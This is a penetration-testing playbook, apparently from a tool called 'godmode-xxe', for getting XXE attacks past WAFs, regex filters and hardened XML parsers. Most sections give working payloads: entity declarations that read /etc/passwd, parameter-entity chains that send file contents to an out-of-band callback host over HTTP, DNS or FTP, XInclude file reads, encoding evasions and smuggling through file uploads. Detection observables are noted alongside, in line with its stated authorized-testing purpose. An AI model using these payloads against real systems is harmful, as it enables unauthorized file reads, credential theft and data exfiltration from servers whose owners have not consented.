# XXE WAF / Filter / Parser Bypass Playbook — `godmode-xxe`

Each bypass is paired with the defense it defeats and the observable it leaves. Authorized testing only. XXE filtering happens at two layers — a **WAF/regex** in front, and the **XML parser's own hardening** — so identify which one is blocking you before crafting.

---

## 1. Encoding — defeats signature WAFs that only scan UTF-8 bytes

| Defeats | Technique |
|---|---|
| regex matching `<!DOCTYPE`/`<!ENTITY` in UTF-8 | Submit the body in **UTF-16** (LE/BE with BOM), **UTF-7**, **EBCDIC (cp037)**, or **UTF-32**. The parser honours `encoding="..."`/BOM; the WAF scanning for ASCII `<!ENTITY` sees different bytes. |
| | ```<?xml version="1.0" encoding="UTF-16"?>``` — and actually transcode the whole body (`iconv -t UTF-16`). |
| | UTF-7: `+ADw-!DOCTYPE...` style; rare but some legacy parsers accept it. |

Observable: body charset mismatch vs. `Content-Type`; a WAF that logs decoded bodies may still catch it.

## 2. Keyword / token obfuscation — defeats naive string filters

```xml
<!-- SYSTEM blocked → PUBLIC (same external-entity semantics) -->
<!ENTITY xxe PUBLIC "-//x//y" "file:///etc/passwd">
<!-- whitespace/newlines inside the markup declaration -->
<!DOCTYPE r [<!ENTITY
  xxe
  SYSTEM
  "file:///etc/passwd">]>
<!-- parameter-entity indirection: no literal file:// / SYSTEM in the submitted body -->
<!DOCTYPE r [<!ENTITY % ext SYSTEM "http://<id>.oast.site/x.dtd"> %ext;]>
```
The last one is the strongest: the dangerous tokens live in *your* DTD, so a WAF inspecting only the request body sees just a URL.

## 3. Egress-scheme swap — defeats network filters keyed on one scheme

| Defeats | Technique |
|---|---|
| `XML_PARSE_NONET`/`no_network` that **only blocks `http:`** (PHP libxml) | Use `ftp://`, `php://`, `file://`, `jar:`, `netdoc:` for exfil/read instead of `http:` — PT Swarm "Impossible XXE in PHP" |
| HTTP egress firewalled, DNS allowed | DNS-label exfil (`%file;.<id>.oast.site`) |
| HTTP egress firewalled, FTP allowed | FTP OOB (`ftp://<id>.oast.site:2121/%file;`) — also carries longer payloads than DNS |
| all outbound blocked | **local DTD reuse** (see `arsenal.md` §6) — zero egress, leak via parser error |
| libxml2 2.13+ consumer (lxml, Nokogiri, xmllint) built without its HTTP client: entities resolve but no HTTP callback | error-based or local DTD before concluding "not vulnerable" |

## 4. DOCTYPE-node filters that run *after* parse — defeats SAST/DOM allowlists

PT Swarm's "impossible XXE": a filter that walks the parsed DOM looking for a `DOCTYPE`/doctype node and rejects it runs **after** libxml has already resolved parameter entities during parsing. Put the whole attack in parameter entities in the internal subset (or an external DTD pulled by a param entity) so it fires *before* the node check ever sees the tree.

```xml
<!DOCTYPE r [
  <!ENTITY % a SYSTEM "file:///etc/passwd">
  <!ENTITY % b "<!ENTITY &#x25; c SYSTEM 'http://<id>.oast.site/?%a;'>">
  %b; %c;
]><r/>
```
Observable: the OOB callback fires even though the app logs "request rejected".

## 5. "DOCTYPE blocked entirely" → XInclude — defeats input that forbids a prolog/DTD

When the server inserts your value into its own XML (so you can't add `<!DOCTYPE>`), use XInclude — no DTD required:

```xml
<r xmlns:xi="http://www.w3.org/2001/XInclude">
  <xi:include parse="text" href="file:///etc/passwd"/>
</r>
```
Requires the parser to have XInclude enabled (many Java/Xerces configs do). `parse="text"` reads raw files; omit it for XML/SSRF.

## 6. Delivery-format smuggling — defeats WAFs that model only XML Content-Types

The WAF inspects `application/xml`/`text/xml` bodies but not binary uploads:

- **SVG / image upload** — WAF treats it as an image; the thumbnailer parses it as XML.
- **OOXML (DOCX/XLSX/PPTX)** — a ZIP; the DOCTYPE lives in an inner part the WAF never unzips.
- **PDF/XFA** — XML inside a PDF reaches content-extraction backends (Tika CVE-2025-54988) that the WAF treats as an opaque document.
- **SAML** — base64 (+DEFLATE) encoded; signature WAFs rarely decode-and-reparse the assertion.

Observable: upload/import endpoints emitting outbound DNS/HTTP right after accepting a "document/image".

## 7. Entity-nesting / general-entity limits — defeats parsers that forbid nested general entities

General entities can't be nested the way OOB exfil needs, and some parsers forbid entity references in the internal subset's markup. **Parameter entities (`%x;`)** are the workaround and belong in an external DTD; that's why the external-DTD pattern is the canonical blind-XXE technique rather than a one-shot internal-subset payload.

## 8. Parser-hardening bypasses (when the XML lib is partly locked down)

| Hardening in place | Try |
|---|---|
| external **general** entities off, parameter entities still processed | param-entity OOB (most libxml2 defaults historically allowed this) |
| `disallow-doctype-decl` **not** set but resolver present | XInclude, or a schema/XSD `schemaLocation` SSRF |
| DTD allowed, network off | local-DTD-reuse error exfil |
| `disallow-doctype-decl` set, but XSD validation resolves `schemaLocation` | external schema fetch → XXE/SSRF (GeoTools `gt-xsd-core`, CVE-2025-30220) |
| Python app on lxml 5.x hardened `XMLParser()`, but streaming via `iterparse()` / `ETCompatXMLParser()` | those two still resolved external entities by default until lxml 6.1.0 (CVE-2026-41066) |
| `.NET` `XmlResolver=null` but legacy `XmlDocument` path exists | find the un-hardened parse path (file import vs. API body) — CVE-2024-30043 was a *second* parse path |

## 9. sqlmap-style automation note

There is no single XXE tamper framework; use **XXEinjector** (Ruby `XXEinjector.rb` or Python 3 `XXEinjector.py`; `--oob`, `--enumports`, `--localdtd`, brute `--path`) for file read/OOB, **Burp Collaborator** for the callback channel, and craft the encoding/scheme bypass by hand against the observed block. Fingerprint the parser (error strings: `libxml`, `org.apache.xerces`, `System.Xml`, `expat`) before choosing a bypass.

## Detection note (for the report)
Every bypass leaves a tell: charset/`Content-Type` mismatch (encoding bypass), outbound DNS/HTTP/FTP from the app host right after an XML/upload parse (OOB), parser errors citing external URIs (error-based), uploads of SVG/OOXML/PDF that contain a DOCTYPE, and reads of `/etc/passwd`/app config by the web process. The bypass succeeding silently — a callback with no corresponding block in the WAF log — *is* the finding; tie it to what the client's WAF/egress controls did or didn't catch.
